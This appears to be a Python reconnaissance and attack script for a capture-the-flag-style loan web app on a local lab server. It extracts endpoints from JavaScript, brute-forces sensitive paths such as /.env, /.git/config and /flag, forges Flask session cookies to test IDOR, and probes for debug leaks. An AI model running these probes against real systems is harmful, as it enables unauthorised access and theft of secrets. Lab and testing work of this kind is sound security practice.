import requests
import re
import json

TARGET = "http://127.0.0.1:32789"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

# 1. Extract all JS files and inline scripts from all known pages
print("[*] Step 1: Extracting JS sources from all pages...")
pages = ["/", "/login", "/home", "/profile", "/loan_details", "/amortization?term=60"]
js_files = set()
inline_scripts = []

for page in pages:
    try:
        r = requests.get(TARGET + page, cookies=COOKIE, timeout=10)
        # Find script src
        for m in re.finditer(r'<script[^>]+src=["\']([^"\']+)["\']', r.text):
            js_files.add(m.group(1))
        # Find inline scripts
        for m in re.finditer(r'<script[^>]*>(.*?)</script>', r.text, re.DOTALL):
            if m.group(1).strip():
                inline_scripts.append((page, m.group(1).strip()))
    except Exception as e:
        print(f"  Error fetching {page}: {e}")

print(f"  Found {len(js_files)} JS files: {js_files}")
print(f"  Found {len(inline_scripts)} inline scripts")

# Fetch JS file contents
js_contents = {}
for js in js_files:
    url = TARGET + js if js.startswith("/") else TARGET + "/" + js
    try:
        r = requests.get(url, cookies=COOKIE, timeout=10)
        js_contents[js] = r.text
        print(f"  Fetched {js}: {len(r.text)} bytes")
    except:
        pass

# Search for API endpoints, URLs, fetch/ajax calls in all JS
print("\n[*] Step 2: Searching for hidden endpoints in JS...")
url_patterns = [
    r'["\'](/api/[^"\']+)["\']',
    r'["\'](/v[0-9]/[^"\']+)["\']',
    r'fetch\(["\']([^"\']+)["\']',
    r'\.ajax\([^)]*url:\s*["\']([^"\']+)["\']',
    r'\.get\(["\']([^"\']+)["\']',
    r'\.post\(["\']([^"\']+)["\']',
    r'XMLHttpRequest[^;]*open\(["\'][A-Z]+["\'],\s*["\']([^"\']+)["\']',
    r'action=["\']([^"\']+)["\']',
    r'href=["\'](/[^"\']+)["\']',
    r'url:\s*["\']([^"\']+)["\']',
    r'endpoint["\s:=]+["\']([^"\']+)["\']',
    r'["\'](/[a-z_]+/[a-z_]+)["\']',  # two-segment paths
]

found_urls = set()
all_js = "\n".join(js_contents.values())
for pattern in url_patterns:
    for m in re.finditer(pattern, all_js, re.IGNORECASE):
        found_urls.add(m.group(1))

# Also search inline scripts
for page, script in inline_scripts:
    for pattern in url_patterns:
        for m in re.finditer(pattern, script, re.IGNORECASE):
            found_urls.add(m.group(1))

print(f"  Found {len(found_urls)} potential URLs:")
for u in sorted(found_urls):
    print(f"    {u}")

# 2. Directory brute-force with common paths
print("\n[*] Step 3: Directory brute-force...")
wordlist = [
    "/api", "/api/v1", "/api/v2", "/api/flag", "/api/config", "/api/user", "/api/users",
    "/api/admin", "/api/session", "/api/token", "/api/auth", "/api/login",
    "/admin", "/administrator", "/dashboard", "/console", "/debug",
    "/flag", "/flag.txt", "/secret", "/config", "/config.json", "/config.yaml",
    "/env", "/.env", "/.git/config", "/robots.txt", "/sitemap.xml",
    "/swagger", "/swagger.json", "/openapi.json", "/docs", "/api-docs",
    "/graphql", "/graphiql", "/playground",
    "/backup", "/dump", "/db", "/database", "/data",
    "/upload", "/download", "/file", "/files", "/static/flag",
    "/user/1", "/user/profile", "/users/1", "/account",
    "/settings", "/system", "/status", "/health", "/info",
    "/.well-known/security.txt", "/security.txt",
    "/actuator", "/metrics", "/trace", "/heapdump",
    "/server-status", "/server-info",
]

interesting = []
for path in wordlist:
    try:
        r = requests.get(TARGET + path, cookies=COOKIE, allow_redirects=False, timeout=5)
        if r.status_code not in (404, 302, 301):
            interesting.append((path, r.status_code, len(r.text)))
            print(f"  {path} -> {r.status_code} ({len(r.text)}B)")
        elif r.status_code == 302:
            loc = r.headers.get("Location", "")
            if loc != "/login" and loc != "/home":
                interesting.append((path, 302, loc))
                print(f"  {path} -> 302 -> {loc}")
    except:
        pass

# 3. Test IDOR on user_id
print("\n[*] Step 4: Testing IDOR on user_id...")
for uid in ["1", "2", "0", "admin", "100"]:
    # Modify session cookie to test different user IDs
    # Flask session is base64 encoded JSON
    import base64
    try:
        sess_payload = base64.urlsafe_b64encode(json.dumps({"user_id": uid}).encode()).decode().rstrip("=")
        test_cookie = {"session": f"{sess_payload}.test.test"}
        r = requests.get(TARGET + "/home", cookies=test_cookie, allow_redirects=False, timeout=5)
        print(f"  user_id={uid} -> {r.status_code} ({len(r.text)}B)")
    except Exception as e:
        print(f"  user_id={uid} -> ERROR: {e}")

# 4. Check for debug/error info leakage
print("\n[*] Step 5: Checking for info leakage...")
error_paths = [
    "/nonexistent_path_for_error",
    "/%00",
    "/..;/",
    "/profile?__debug__=1",
    "/home?debug=true",
]
for path in error_paths:
    try:
        r = requests.get(TARGET + path, cookies=COOKIE, timeout=5)
        has_traceback = "Traceback" in r.text or "File \"" in r.text
        has_werkzeug = "Werkzeug" in r.text or "werkzeug" in r.text
        if has_traceback or has_werkzeug or r.status_code == 500:
            print(f"  {path} -> {r.status_code} traceback={has_traceback} werkzeug={has_werkzeug}")
            if has_traceback:
                # Extract traceback snippet
                tb_match = re.search(r'Traceback.*?(?=<)', r.text, re.DOTALL)
                if tb_match:
                    print(f"    Snippet: {tb_match.group(0)[:200]}")
    except:
        pass

# 5. Analyze HTML comments and hidden fields
print("\n[*] Step 6: Checking HTML comments and hidden fields...")
for page in pages:
    try:
        r = requests.get(TARGET + page, cookies=COOKIE, timeout=10)
        comments = re.findall(r'<!--(.*?)-->', r.text, re.DOTALL)
        hidden = re.findall(r'<input[^>]+type=["\']hidden["\'][^>]*>', r.text)
        if comments:
            for c in comments:
                c = c.strip()
                if c and len(c) > 3:
                    print(f"  [{page}] Comment: {c[:200]}")
        if hidden:
            for h in hidden:
                print(f"  [{page}] Hidden field: {h[:200]}")
    except:
        pass

print("\n[*] Done.")
